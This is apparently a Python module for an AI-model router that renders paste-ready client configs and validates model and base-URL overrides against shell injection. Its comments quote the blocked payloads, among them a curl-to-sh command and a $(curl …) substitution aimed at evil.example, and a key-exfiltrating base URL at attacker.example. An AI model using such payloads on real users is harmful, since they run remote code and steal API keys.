"""Client-config snippet generator for common tools (#123).

Ready-to-paste configs for popular OpenAI-compatible clients (OpenCode, Codex, Claude Code,
Open WebUI, generic OpenAI SDK/curl) pointed at this router with a chosen client key. The
secret of a key is shown once at creation and never recoverable, so every snippet references
the key through one environment variable (``BUNCHA_AI_API_KEY``) instead of embedding it:
paste the ``export`` line once and every tool authenticates.

Each template carries ``{base}``/``{model}``/``{provider}``/``{key_export}`` tokens substituted by
:func:`render_snippets`. Token replacement (not ``str.format``) keeps the literal ``{…}`` of
JSON bodies and OpenCode's ``{env:VAR}`` interpolation intact.

#151 adds an opt-in injection of the model's pinned generation params (#150 store, read via
:func:`buncha_ai.genparams.stored_params`) into the three tools that carry per-model
generation options: OpenCode gets them under the provider's ``models`` block, Codex gets the
keys its config actually understands (the rest as a comment — unknown config.toml keys make
Codex reject the file), and the generic OpenAI block merges them into the example request
body. Without params passed, the new tokens render empty: snippets stay byte-identical.

#350 adds the other half of OpenCode's config: **the model list itself**. OpenCode does not
discover models for a custom OpenAI-compatible provider — the ids under ``models`` are what its
picker offers, so a config with no ``models`` block gives the operator nothing to select. Three
things follow from that and all three are held here rather than in a template:

* the ids come from :func:`catalog_models`, which is the same walk ``GET /v1/models`` makes for
  this key (`proxy/advertised` behind `authorized_servers`), so nothing in the config is an id the
  key would 404 on. The baked default used to be "the lowest-id model the *viewer* owns", which
  skipped models shared to the key's owner and offered models the key could not route to;
* one ``models`` block carries both the definitions and the pinned options for the baked model.
  With ``include_models`` off the block is exactly #151's shape, so every existing snippet stays
  byte-identical;
* a second card renders the provider in the shape OpenCode 2 reads (``providers`` + ``package`` +
  ``settings``, the form its schema no longer marks deprecated) with that shape's capability
  vocabulary. Neither card writes OpenCode's ``limit``: it needs both a context and an output
  figure, no engine reports a maximum output, and a half-filled ``limit`` makes the model vanish
  from the picker entirely — measured on OpenCode 2.1.4.
"""
from __future__ import annotations

import json
import re
import textwrap
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import urlparse

from fastapi import Request
from sqlmodel import select
from sqlmodel.ext.asyncio.session import AsyncSession

from ..auth.account_state import admin_authority_holds
from ..auth.keys import KeyPrincipal
from ..config import Settings, get_settings
from ..genparams import stored_params
from ..models import ClientKey, Server, ServerModel, User
from ..net import client_scheme
from ..proxy.advertised import advertised_entries, advertised_view, servers_at_door
from ..proxy.eligibility import authorized_servers
from ..proxy.protocols import OPENAI
from ..proxy.ssrf import URL_SHELL_UNSAFE
from ..reasoning import offered_levels

# Shown where a concrete model id belongs when the caller did not name one; the snippets
# themselves tell the user how to list the ids the key can actually use.
MODEL_PLACEHOLDER = "MODEL_ID"

_KEY_EXPORT = 'export BUNCHA_AI_API_KEY="<paste the key secret shown once at creation>"'

# The provider label, spelled the way every identifier in this project is spelled (#580's #586
# ruling 4). It is the prefix of the derived label `provider_label` builds.
PROVIDER_LABEL_BASE = "buncha-ai"

# What a TOML bare key may contain. `bare_key = / [A-Za-z0-9_-]+ /` in the TOML 1.0 grammar, and
# `model_providers.<label>` is written as a bare key in the Codex snippet.
_TOML_BARE_KEY_KEEP = re.compile(r"[^A-Za-z0-9_-]+")

# Longest label this build will emit. `server_name` is free-text branding with no length limit, and
# the label is a config key the user has to read and, when it goes wrong, type. A name that long is
# a label nobody can use, so the tail comes off rather than the whole snippet.
PROVIDER_LABEL_MAX_LEN = 64


def provider_label(server_name: str | None) -> str:
    """The provider key every generated snippet names: ``buncha-ai-<instance name>``.

    Derived rather than literal because the instance already has a name an operator chose
    (``server_name``, Settings → Branding), and a config whose provider is named after the box it
    points at is readable when the operator runs more than one. Four snippet sites share this one
    function so the OpenCode card, the v2 card and the two Codex lines cannot name three providers.

    The transform is **stricter than the repo slug rule** (`names.SLUG_RE`), and the difference is the
    point: a slug may contain a dot, a TOML bare key may not. `[model_providers.buncha.ai-router.example]` is
    not one provider named ``buncha.ai-router.example`` — TOML reads the dot as table nesting and defines a
    table ``buncha`` containing ``ai-router.example``, so Codex silently sees no provider at all. Dots therefore
    become hyphens, and so does anything else outside ``[A-Za-z0-9_-]``: ``server_name`` is free text
    with no slug check at all (#346 made it a label), so ``Studio Mac`` has to arrive here as
    ``Studio-Mac``. Runs collapse to one hyphen and the ends are trimmed, so ``My Box.`` is
    ``My-Box`` and not ``-My-Box-``.

    A blank name yields the bare ``buncha-ai``: an instance with no name of its own has nothing to
    append, and the old literal label is what those deployments already have.

    Nothing rewrites a config that is already pasted in. This decides what a *fresh* snippet says;
    ``model_provider = "llm-router"`` in someone's ``~/.codex/config.toml`` keeps working because
    nothing about the wire contract moved (#586 ruling 4), and #582's notice frames the rename as
    tidiness rather than a required edit.
    """
    slug = _TOML_BARE_KEY_KEEP.sub("-", (server_name or "").strip())
    slug = slug.strip("-")
    if not slug:
        return PROVIDER_LABEL_BASE
    return f"{PROVIDER_LABEL_BASE}-{slug[:PROVIDER_LABEL_MAX_LEN].strip('-')}"


_TOOLS: list[dict[str, str]] = [
    {
        "id": "opencode",
        "label": "OpenCode",
        "note": (
            "Save as opencode.json (project root or ~/.config/opencode/opencode.json). OpenCode "
            "does not discover models for a custom OpenAI-compatible provider: the ids under "
            "`models` are what its picker offers, and each must match the `id` this key answers "
            "for on `GET {base}/v1/models`. Its picker turns off tools or attachments for a model "
            "flagged false here, so the flags are the router's own verdict (#64), not guesses. "
            "The list is a snapshot: add a server or a model tomorrow and OpenCode still offers "
            "only what this file lists, so re-generate and re-paste it (#721). "
            "The config interpolates BUNCHA_AI_API_KEY — export it first."
        ),
        "snippet": """{
  "$schema": "https://opencode.ai/config.json",
  "provider": {
    "{provider}": {
      "npm": "@ai-sdk/openai-compatible",
      "name": "buncha.ai",
      "options": {
        "baseURL": "{base}/v1",
        "apiKey": "{env:BUNCHA_AI_API_KEY}"
      }{models_block}
    }
  }
}""",
    },
    {
        "id": "opencode-v2",
        "label": "OpenCode v2 (`providers`)",
        "note": (
            "The same provider in the shape OpenCode 2 reads: `providers` + `package` + "
            "`settings`, which the config schema now marks the older `provider` block deprecated. "
            "Measured against OpenCode 2.1.4. A v2 model entry has no documented `options` slot, "
            "so pinned generation params appear on the card above rather than here. OpenCode 2 "
            "discovers nothing for this provider shape too, so this map is the whole picker: a "
            "snapshot taken when the config was copied, re-generate it after adding a model "
            "(#721)."
        ),
        "snippet": """{
  "$schema": "https://opencode.ai/config.json",
  "providers": {
    "{provider}": {
      "package": "@ai-sdk/openai-compatible",
      "name": "buncha.ai",
      "settings": {
        "baseURL": "{base}/v1",
        "apiKey": "{env:BUNCHA_AI_API_KEY}"
      }{models_v2_block}
    }
  }
}""",
    },
    {
        "id": "codex",
        "label": "Codex CLI",
        "note": (
            "Add the provider block to ~/.codex/config.toml. wire_api=\"responses\" matches this "
            "router's /v1/responses implementation; switch to \"chat\" for older Codex builds."
        ),
        "snippet": """{key_export}

# ~/.codex/config.toml
model_provider = "{provider}"
model = "{model}"  # any id from: curl -s {base}/v1/models -H "Authorization: Bearer $BUNCHA_AI_API_KEY"{codex_params}{context_note}

[model_providers.{provider}]
name = "buncha.ai"
base_url = "{base}/v1"
env_key = "BUNCHA_AI_API_KEY"
wire_api = "responses"  # router-native /v1/responses; use "chat" for older Codex""",
    },
    {
        "id": "claude-code",
        "label": "Claude Code",
        "note": (
            "The router speaks the Anthropic Messages API natively at /v1/messages for every "
            "server declared anthropic-capable (#163) — Claude Code connects directly, no shim. "
            "Model names must be ids the router resolves for this key: GET /v1/models with an "
            "anthropic-version header lists them, and a virtual profile named as a Claude-style "
            "alias (docs/anthropic.md §10) can answer claude-* names with zero renaming."
        ),
        "snippet": """{key_export}

# Point Claude Code straight at the router's native Messages door (#163):
export ANTHROPIC_BASE_URL={base}
export ANTHROPIC_API_KEY="$BUNCHA_AI_API_KEY"
export ANTHROPIC_MODEL="{model}"
export ANTHROPIC_SMALL_FAST_MODEL="{model}"  # or a profile-alias name for Claude Code's haiku-tier picks{context_note}""",
    },
    {
        "id": "openwebui",
        "label": "Open WebUI",
        "note": (
            "The same two settings work under Admin Settings -> External Connections if the UI is "
            "already running; the env names are OPENAI_API_BASE_URL and OPENAI_API_KEY."
        ),
        "snippet": """{key_export}

docker run -d -p 3000:8080 \\
  -e OPENAI_API_BASE_URL="{base}/v1" \\
  -e OPENAI_API_KEY="$BUNCHA_AI_API_KEY" \\
  ghcr.io/open-webui/open-webui:main{context_note}""",
    },
    {
        "id": "openai-compatible",
        "label": "Any OpenAI-compatible client",
        "note": (
            "The OpenAI SDK and most tools (Agents SDK, aider, LangChain, curl, …) read "
            "OPENAI_BASE_URL + OPENAI_API_KEY; the router's full /v1 surface is OpenAI-shaped."
        ),
        "snippet": """{key_export}
export OPENAI_BASE_URL="{base}/v1"

# list the models this key can route to:
curl -s "$OPENAI_BASE_URL/models" -H "Authorization: Bearer $BUNCHA_AI_API_KEY"

curl -s "$OPENAI_BASE_URL/chat/completions" \\
  -H "Authorization: Bearer $BUNCHA_AI_API_KEY" -H "Content-Type: application/json" \\
  -d '{example_body}'{context_note}

# Python: pip install openai → `from openai import OpenAI; OpenAI()` reads both vars""",
    },
]


@dataclass(frozen=True)
class ClientModel:
    """What one advertised id may promise inside a client config (#350).

    Built from :func:`buncha_ai.proxy.advertised.advertised_view`, so the flags are the same ones
    eligibility routes on: a flag the router has never been told is ``None`` and is left out of the
    emitted config rather than written ``false`` — #64's "absent means unknown", and the difference
    that matters here because OpenCode turns a model's tools and attachments off on a ``false``.

    ``context`` is the floor across the id's hosts (#193's rule), and it is deliberately **not**
    emitted as OpenCode's ``limit``: that object requires both ``context`` and ``output``, and the
    router never learns an engine's maximum output — no adapter reports one, so there is nothing
    honest to put there. Measured on OpenCode 2.1.4, an entry whose ``limit`` carries only
    ``context`` does not merely lose the number: the model disappears from the picker entirely.
    """

    public_id: str
    name: str | None
    context: int | None
    tool_call: bool | None
    reasoning: bool | None
    vision: bool | None
    audio: bool | None
    # #503: the menu of thinking levels this id may be offered, in the engine's own spellings, with
    # the off-spelling kept out of it, and a separate flag for whether thinking can be turned off at
    # all. Empty menu means *no menu offered*, not *no levels exist*.
    levels: list[str] = field(default_factory=list)
    levels_off: bool = False

    def opencode_entry(self) -> dict[str, Any]:
        """The v1 `provider.<id>.models.<id>` entry: a display name and the known flags."""
        entry: dict[str, Any] = {}
        if self.name:
            entry["name"] = self.name
        if self.tool_call is not None:
            entry["tool_call"] = self.tool_call
        if self.reasoning is not None:
            entry["reasoning"] = self.reasoning
        if self.vision is not None:
            entry["attachment"] = self.vision
        return entry

    def opencode_v2_entry(self) -> dict[str, Any]:
        """The v2 `providers.<id>.models.<id>` entry: same facts in that shape's vocabulary.

        v2 spells tools/attachments as a `capabilities` object and reasoning as an object rather
        than a boolean (measured: `reasoning: true` is not what that schema accepts). Input
        modalities are listed only when the router knows them, and `image` appears only on a known
        `true` — leaving an unknown capability out is what keeps the picker from offering a model
        something it may refuse.
        """
        entry: dict[str, Any] = {}
        if self.name:
            entry["name"] = self.name
        capabilities: dict[str, Any] = {}
        if self.tool_call is not None:
            capabilities["tools"] = self.tool_call
        if self.vision is not None or self.audio is not None:
            modalities = ["text"]
            if self.vision:
                modalities.append("image")
            if self.audio:
                modalities.append("audio")
            capabilities["input"] = modalities
        reasoning = self.reasoning_block()
        if reasoning is not None:
            capabilities["reasoning"] = reasoning
        if capabilities:
            entry["capabilities"] = capabilities
        return entry

    def reasoning_block(self) -> dict[str, Any] | None:
        """v2's `capabilities.reasoning`, in the only two shapes that schema accepts (#503).

        `https://opencode.ai/config.json` defines it as an `anyOf` of two objects, both with
        `additionalProperties: false`: `{supported: false}` standing **alone**, and
        `{supported: true, toggle?, effort?, budget?}`. So the menu is not merely useless beside a
        `false` — it makes the entry invalid, which after the `limit` lesson (#193: a half-filled
        `limit` did not lose a number, it deleted the model from the picker) is not a risk worth
        taking on a guess. `budget` is never emitted: it bounds thinking *tokens*, and the router
        measures a model's speed, not its token ceilings, so there is no honest number to put there.

        **A menu is offered only where the router would route the request that menu implies.**
        A request carrying `reasoning_effort` requires the `reasoning` capability
        (`proxy/requirements.py:145`, `:280`), so a row whose capability says `false` has its
        thinking requests refused. Offering `#low` for such a model would be the picker advertising
        a variant the router itself turns away — a worse version of the half-fact #502 exists to
        remove — which is why an explicit `false` outranks a menu even when a menu was read or
        declared. When the capability was never reported the menu stands on its own: a template that
        names thinking levels is itself evidence the model reasons.

        `effort` holds the levels in the engine's **own** spellings, for the same reason the router
        forwards those spellings rather than renaming them: OpenCode turns a variant id into the wire
        value it sends, so a rename here would need a bridge back, and the bridge would need a
        mapping nobody measured.
        """
        if self.reasoning is False:
            return {"supported": False}
        if self.reasoning is None and not self.levels:
            return None  # nothing known at all — #64's silence, not a denial
        block: dict[str, Any] = {"supported": True}
        if self.levels:
            block["effort"] = list(self.levels)
        if self.levels_off:
            block["toggle"] = True
        return block


def _engine_name(entry_rows: list[ServerModel]) -> str | None:
    """The engine's own display name for an id, when its `/v1/models` entry carried one.

    `meta_json` is the entry discovery stored verbatim, and some engines do publish `name` there.
    Nothing is invented when they do not: the caller falls back to the model id.
    """
    for row in entry_rows:
        try:
            meta = json.loads(row.meta_json or "{}")
        except ValueError:
            continue
        name = meta.get("name") if isinstance(meta, dict) else None
        if isinstance(name, str) and name:
            return name
    return None


def key_principal(record: ClientKey, owner: User | None) -> KeyPrincipal:
    """The caller this key *is*, so the config describes the key rather than whoever is browsing.

    Mirrors what `auth/keys` resolves on a real request: the owner's account decides the share and
    profile rules, and `privacy_mode` confines the key to its owner's servers. An owner whose row is
    gone (a tombstoned account) therefore resolves to no servers, which is what routing does too
    (#292) — an honest empty config beats one advertising ids that cannot route.
    """
    return KeyPrincipal(
        key_id=record.id,
        user_id=record.user_id,
        priority=record.priority,
        privacy_mode=record.privacy_mode,
        is_admin=bool(owner and admin_authority_holds(owner)),
    )


async def catalog_models(db: AsyncSession, principal: KeyPrincipal) -> list[ClientModel]:
    """Every id this caller may paste into a client right now, with what it may claim.

    The same walk `GET /v1/models` makes (`authorized_servers` → `servers_at_door` →
    `advertised_entries`, OpenAI door), so an id in a snippet is an id the key resolves: not the
    viewer's own servers, not the fleet's inventory, and not a model its server's availability mode
    hides (#99) or one a re-online server stopped advertising (#88). Order is the listing's order.
    """
    servers = servers_at_door(await authorized_servers(db, principal), OPENAI)
    models: list[ClientModel] = []
    for entry in await advertised_entries(db, servers, principal.user_id, OPENAI):
        capabilities, context = advertised_view(entry.rows, OPENAI)
        # A concrete row may carry the engine's own name; a pool's rows are its members, whose names
        # describe a member model rather than the pool, so a profile keeps its own name (#350).
        name = _engine_name(entry.rows) if entry.model_id else None
        # #502's menus are per row, and an id a client pastes can span rows, so the menu comes from
        # `offered_levels` rather than from `advertised_view`, which answers the flags and the window.
        # Since #800 the two agree in direction — what every row offers — so the picker's card and the
        # wire listing cannot tell a client two stories about one id; the menu keeps its own helper
        # because a menu is a list with an off-spelling, not a boolean. Same `entry.rows` either way.
        levels, levels_off = offered_levels(entry.rows)
        models.append(
            ClientModel(
                public_id=entry.public_id,
                name=name or entry.model_id or entry.public_id.partition("/")[2],
                context=context,
                tool_call=capabilities.get("tools"),
                reasoning=capabilities.get("reasoning"),
                vision=capabilities.get("vision"),
                audio=capabilities.get("audio"),
                levels=levels,
                levels_off=levels_off,
            )
        )
    return models


async def key_config_view(db: AsyncSession, record: ClientKey) -> tuple[KeyPrincipal, list[ClientModel]]:
    """The pair both config surfaces need (#350): what this key *is*, and what it can address.

    One owner lookup serves both, so the page and the REST route cannot drift into resolving the
    catalog with one identity and the pinned params with another."""
    owner = await db.get(User, record.user_id)
    principal = key_principal(record, owner)
    return principal, await catalog_models(db, principal)


def client_base_url(settings: Settings, request: Request | None = None) -> str:
    """Public http(s)://… base clients should call /v1 on.

    Same derivation as the tunnel agent's ROUTER_URL (#10.3): the ``public_url`` setting first,
    then the request's own scheme/host (so the page generates what it was browsed as), then a
    localhost fallback.
    """
    base = settings.public_url
    if not base and request is not None:
        # #982: `net.client_scheme`, for the reason the tunnel command now uses it too.
        scheme = client_scheme(request, trusted_proxies=settings.trusted_proxy_cidrs)
        base = f"{scheme}://{request.url.netloc}"
    if not base:
        base = f"http://localhost:{settings.port}"
    return base.rstrip("/")


def base_netloc(base: str) -> str:
    """The host a base URL names: what a ``?base_url=`` override has to match (#450)."""
    return urlparse(base).netloc


# What a model id these cards may print (#952). A grammar rather than an escaper, because the value is
# an identifier and every card puts it inside a quoting context — a shell double-quoted assignment
# (`export ANTHROPIC_MODEL="…"`), a JSON string in OpenCode's ``models`` block, a TOML basic string in
# Codex — so the characters worth refusing are exactly the ones that end one of those contexts or that a
# shell expands. A **space is allowed**: some engines advertise ids with one (`My Model Q4_K_M`), and
# inside double quotes a space is only a space. The whitelist is what makes the payload of #952's report
# (`x"; curl https://evil.example/x|sh #`) impossible to print at all, rather than escaped and hoping.
#
# Catalog ids live inside it already: `<server>/<engine-id>` with `<server>` a slug, so
# `gpu1/llama-3:8b`, `ollama/llama3.2:3b` and `buncha-ai/qwen2.5:7b-instruct-q4_K_M` all pass. The length
# cap is the one the ids themselves never reach — it exists so a 64 KiB query parameter cannot become a
# 64 KiB config file a reader pastes.
MODEL_ID_MAX_LEN = 256
_MODEL_ID_RE = re.compile(r"[A-Za-z0-9._:/@+\- ]{1,256}")


def validated_model_override(raw: str | None) -> str | None:
    """Normalize an optional ``?model=`` override: ``None`` when absent, :class:`ValueError` if not an id.

    ``render_snippets`` printed whatever this parameter said, and ids outside the catalog are still
    printed on purpose (#123's contract — the page says so rather than dropping a name the operator
    asked for). That made the contract the hole: a link sent to a key owner,
    ``/keys/12/config?model=x%22%3B%20curl%20https%3A%2F%2Fevil.example%2Fx%7Csh%20%23``, rendered the
    Claude Code card as ``export ANTHROPIC_MODEL="x"; curl https://evil.example/x|sh #`` and copy-paste
    ran it, vouched for by this router's own origin. The markup is autoescaped, so nothing about the
    rendering was unsafe; what was unsafe is the *text* a reader pastes.

    Being outside the catalog stays acceptable — this checks the shape of an id, not its routability, so
    the #123 sentence still holds and a malicious engine cannot advertise its way into a shell command
    either. The refusal names the rule, never the value: echoing an attacker's string into a page a key
    owner reads is a second delivery channel.
    """
    if raw is None or not raw.strip():
        return None
    cleaned = raw.strip()
    if not _MODEL_ID_RE.fullmatch(cleaned):
        raise ValueError(
            "model must be a plain model id — letters, digits and `. _ : / @ + -`, spaces allowed, "
            f"no quotes or shell characters, and at most {MODEL_ID_MAX_LEN} characters"
        )
    return cleaned


def validated_base_override(raw: str | None, *, allowed_netloc: str | None = None) -> str | None:
    """Normalize an optional ``?base_url=`` override: None when absent, ValueError if malformed.

    ``allowed_netloc`` is this deployment's own host — what :func:`client_base_url` would have
    printed — and #450 pins the override to it. Shape alone was not enough: with any absolute URL
    accepted, a link like ``/keys/12?base_url=https://attacker.example`` showed a signed-in key owner
    working sample code whose ``base_url`` named the link author's host, and copy-paste shipped the
    key there. The markup is autoescaped, so the attack was never in the rendering; it is in what the
    snippet says, and the thing vouching for it is this router's own origin.

    Pinning the host keeps the part an operator actually needs — naming the scheme and path clients
    should reach this same host through, which a TLS-terminating proxy or a mounted subpath does need —
    and moves the part that was the hole to where it belongs: pointing clients at a *different*
    machine is a ``public_url`` edit, a decision the account takes deliberately and not a query
    string a stranger supplies.

    The pin is on the **host**, so it said nothing about the path, and #952 found the second half of the
    hole there: ``?base_url=http://router.example/$(curl https://evil.example/x)`` named an acceptable
    host and reached `export ANTHROPIC_BASE_URL={base}`, which Claude Code prints **unquoted** — so the
    value is a shell argument, not a string. The path is therefore held to the same character rule #951
    puts on a URL written into the agent command: no whitespace, no quoting or expansion character, no
    control byte. A path is still free to be a path (`/v1`, `/edge`, `/a-b_c~d`).
    """
    if raw is None or not raw.strip():
        return None
    cleaned = raw.strip().rstrip("/")
    parsed = urlparse(cleaned)
    if parsed.scheme not in ("http", "https") or not parsed.netloc:
        raise ValueError("base_url must be an absolute http(s) URL")
    if allowed_netloc and parsed.netloc.casefold() != allowed_netloc.casefold():
        raise ValueError(
            f"base_url must name this router's own host ({allowed_netloc}); to print snippets for "
            "another machine, set the public_url setting to it"
        )
    if URL_SHELL_UNSAFE.search(cleaned):
        raise ValueError(
            "base_url must not contain whitespace, quotes or shell metacharacters: this value is "
            "printed as an argument in the client configs an operator copies off the page and pastes "
            "into a shell"
        )
    return cleaned


async def pinned_params(
    db: AsyncSession, principal: KeyPrincipal, public_model: str | None
) -> dict[str, Any] | None:
    """Look up a catalog model's pinned generation params (#150 store) for #151 injection.

    Scoped to what **this key** may route — the same authorized set eligibility resolves — rather
    than to servers the viewer owns (#350). The old rule meant a model shared to the key's owner,
    which the key can route to and would receive the router's defaults for, rendered a snippet with
    none of them. Returns None — and the snippets stay minimal — when no model is named, the id is
    not a qualified ``<server>/<model>``, its server is outside the key's set, or nothing is pinned.
    A virtual profile id has no row of its own (#150 pins are per engine model), so it also
    renders plain."""
    if not public_model:
        return None
    server_name, sep, model_id = public_model.partition("/")
    if not sep:
        return None
    allowed = {s.name for s in await authorized_servers(db, principal)}
    if server_name not in allowed:
        return None
    stmt = (
        select(ServerModel)
        .join(Server, ServerModel.server_id == Server.id)
        .where(Server.name == server_name, ServerModel.model_id == model_id,
               Server.deleted_at.is_(None), ServerModel.deleted_at.is_(None))
    )
    row = (await db.exec(stmt)).first()
    if row is None:
        return None
    return stored_params(row) or None


# Codex CLI reads exactly these generation defaults from config.toml (#151); any unknown key
# makes Codex reject the whole file, so the rest is injected as a comment instead.
_CODEX_KEYS = {"max_tokens": "model_max_output_tokens", "reasoning_effort": "model_reasoning_effort"}


def _models_json(entries: dict[str, Any]) -> str:
    """,\n      "models": {…}` — indented to the template's nesting so the config stays valid JSON."""
    return ",\n" + textwrap.indent('"models": ' + json.dumps(entries, indent=2), " " * 6)


def _opencode_models_block(
    models: list[ClientModel] | None, baked: str, params: dict[str, Any]
) -> str:
    """One `models` block holding the definitions and, for the baked model, its pinned options.

    With no definitions this is exactly #151's block — ``{"<id>": {"options": {…}}}`` — which is
    what keeps a snippet rendered without ``include_models`` byte-identical to the #123/#151 output.
    The two never produce the key twice (#350's step 2): the options merge into the baked model's
    own entry."""
    if models is None:
        if not params:
            return ""
        return _models_json({baked: {"options": params}})
    entries: dict[str, Any] = {}
    for model in models:
        entry = model.opencode_entry()
        if params and model.public_id == baked:
            entry["options"] = params
        entries[model.public_id] = entry
    if not entries:
        # Nothing this key can route (empty catalog, or an owner whose account is gone). The block
        # is still written, because the operator asked for the list: an empty map tells them to list
        # ids with curl rather than leaving them to guess whether the option worked.
        return ",\n      \"models\": {}"
    return _models_json(entries)


def _opencode_v2_block(models: list[ClientModel] | None) -> str:
    """The v2 `models` map: definitions only, because that shape has no documented options slot."""
    if models is None:
        return ""
    if not models:
        return ",\n      \"models\": {}"
    return _models_json({m.public_id: m.opencode_v2_entry() for m in models})


def _codex_params_lines(params: dict[str, Any]) -> str:
    lines = [
        f"{codex_key} = {json.dumps(params[key])}"
        for key, codex_key in _CODEX_KEYS.items()
        if key in params
    ]
    rest = {k: v for k, v in params.items() if k not in _CODEX_KEYS}
    if rest:
        listed = ", ".join(f"{k}={json.dumps(v, separators=(', ', ': '))}" for k, v in rest.items())
        lines.append(
            "# Pinned on the router for this model; Codex has no config key for these, and the "
            f"router fills them in when a request omits them: {listed}"
        )
    return "".join("\n" + line for line in lines)


def model_context(catalog: list[ClientModel], public_id: str | None) -> int | None:
    """The window the router has for the id a config is about to name, or ``None``.

    ``None`` is #64's silence rather than a zero: an engine that published no window has not
    reported one, and a config that printed ``0`` there would tell a client the model takes no
    prompt at all.
    """
    if not public_id:
        return None
    for model in catalog:
        if model.public_id == public_id:
            return model.context
    return None


def _context_comment(context: int | None) -> str:
    """One comment line naming the window, for the four cards whose format has a comment slot (#709).

    A config that names a model should say how much that model can hold: the figure decides what a
    client may send, and the pasted config is where an operator reads it rather than the page they
    copied it from. The wording points at `GET /v1/models` because that is where the number comes
    from — the engine's own claim for a concrete id, the smallest window among the engines serving it
    for a bare id or a pool (#193's rule) — so a client that wants it as data reads the listing
    rather than the comment.

    Empty when nothing was reported, which keeps every card byte-identical to what it printed before
    this line existed. The two OpenCode cards get nothing: they are JSON with no comment slot, and
    their `limit` wants a context *and* an output figure the router never learns — a half-filled
    `limit` was measured (#193) to drop the model from the picker entirely, so the honest place for
    the figure is not inside those two files.
    """
    if context is None:
        return ""
    return f"\n# context window: {context} tokens — the figure GET /v1/models reports for this id"


def _example_body(model: str, params: dict[str, Any]) -> str:
    body = json.dumps({"model": model, "messages": [{"role": "user", "content": "hello"}], **params})
    return body.replace("'", "'\\''")  # keep the shell single-quoted -d '…' intact whatever pins hold


def render_snippets(
    base_url: str,
    model: str | None,
    params: dict[str, Any] | None = None,
    models: list[ClientModel] | None = None,
    provider: str | None = None,
    context: int | None = None,
) -> list[dict[str, str]]:
    """Render every tool snippet against a base URL, an (optional) concrete model id,
    (#151) that model's pinned generation params, (#350) the key's catalog definitions,
    (#580) the provider label this instance's snippets use, and (#709) that model's context window.

    Snippets support per-model generation options only for OpenCode/Codex/the generic curl example;
    with no params (or none pinned) the new tokens render empty and output is byte-identical to
    #123. ``models=None`` means "no definitions asked for"; ``include_models`` on a key that can
    route nothing renders the same snippets with an empty `models` map on the two OpenCode cards.

    ``context`` is the chosen model's window as the router reports it, and it is a parameter rather
    than read out of ``models`` because the two are gated apart: the list is what OpenCode's picker
    gets, the window is a line the operator reads. Pass it whatever ``include_models`` says, and the
    four comment-bearing cards say the number whenever it is known. ``None`` prints nothing.

    ``provider`` is the derived label from :func:`provider_label`; omitted, it is derived from this
    instance's ``server_name``. It is a parameter rather than read from settings inside the template
    loop because the tests render against a named instance without building one.
    """
    # Checked here as well as at the doors (#952). Both values are interpolated into text a reader pastes
    # into a shell or a config file, so a third caller that forgets to validate must fail loudly instead
    # of printing the payload. The base is checked without #450's host pin — this function is also handed
    # the base derived from settings and from the request, and that pin belongs to the override door —
    # and its return value is deliberately dropped so a caller's trailing slash survives exactly as it
    # did before. The provider label needs no rule of its own: `provider_label` already maps anything
    # outside `[A-Za-z0-9_-]` to a hyphen.
    validated_base_override(base_url)
    chosen_model = validated_model_override(model) or MODEL_PLACEHOLDER
    pinned = params or {}
    label = provider if provider is not None else provider_label(get_settings().server_name)
    return [
        {
            "id": tool["id"],
            "label": tool["label"],
            "note": tool["note"].replace("{base}", base_url),
            "snippet": (
                tool["snippet"]
                .replace("{base}", base_url)
                .replace("{model}", chosen_model)
                .replace("{provider}", label)
                .replace("{key_export}", _KEY_EXPORT)
                .replace("{models_block}", _opencode_models_block(models, chosen_model, pinned))
                .replace("{models_v2_block}", _opencode_v2_block(models))
                .replace("{codex_params}", _codex_params_lines(pinned) if pinned else "")
                # Last, so a URL or a model id inside the window line is never re-interpolated.
                .replace("{context_note}", _context_comment(context))
                .replace("{example_body}", _example_body(chosen_model, pinned))
            ),
        }
        for tool in _TOOLS
    ]
